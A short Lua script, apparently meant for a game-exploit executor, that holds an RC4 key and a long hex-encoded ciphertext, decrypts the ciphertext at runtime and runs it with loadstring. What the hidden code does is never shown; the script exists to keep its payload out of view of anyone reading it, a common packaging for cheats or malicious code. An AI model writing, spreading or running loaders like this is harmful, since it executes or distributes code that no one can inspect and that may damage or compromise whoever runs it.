--[[ ⚓ El Capitan on top ]]
local k="f05e8e75f4e663f0892834b51824346ed201bfef9caa8658edc117d535bdcb8d"
local d="5b884290caea53e7161b22fa5893fb3e07237343105891ec8766bf613929f68189c11cb3ed54fda96dc9fd529eec183ac1bef08f9a264499fe00a965234619f6d41b00f7b9fdf04e25605fe925ca2fa4a02eac567321d100332833b844e9d229f90977871c05f0a04fdf4905c6e04000ba9c51df2c22a29ff735d1a668fa57cbf33dcb73e51c7584a6af9244fe55cf2c03c14f92fd09d76249fc338ec9c101359d35d888df478f64a4e75cfd9d7118d0c016365139a21ee4894feb58c9c4beb8302a77aeb5aa261bcddc5fcbbed4e07a991a17a7c3738d8dc64627dea7eaba2e36346ddfb6450e346ecc203d2da936bc4e84b17cb3903d579c4efadb26373b387545c78c07693f2ab48d48217b46a536cc2cb9228ba14c96cf9cfd5df0d8978454905e75302414a15e5e5a1377841c83afefb0efc6473deadd4b106e49b0d64894b917a43b42e802ea238d645565d3416e05b2677e38d4a542f06e4d7f7f7b5d17de139dbe202ad526a884edbacdb3ad031f6a7e83240371a61ab1f12e5c7c955df67eed1d7ac401703499893e9e84e5b97167645869ca9015719328cd8a9c3931dfcab5ecc0bc6b169ed0f6fd4015a78222dfa26cf571679791ad093f766358c6629beb47e0cae3099f78501dbf56527bcbc638c2b4720dd5fb60e790b075aa29e83320f7c13f96b1fab97fb5b4990813972f5751ef56dec1c9387f552ec2eb7a37d1f78f2f0c5746f563765bc8750fef5fc83b2787fc31e95b17957a348e0da8c0372c4bfae0d2585f9e641909e245867b4981b368a01f84efa743b212250c861a1bedca7336a23eca5140d2474bdaff0ae13ef620dbb7d7378be8d6eb1b2aae104b27a83837e57c3ea3fbfec9d1831c"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
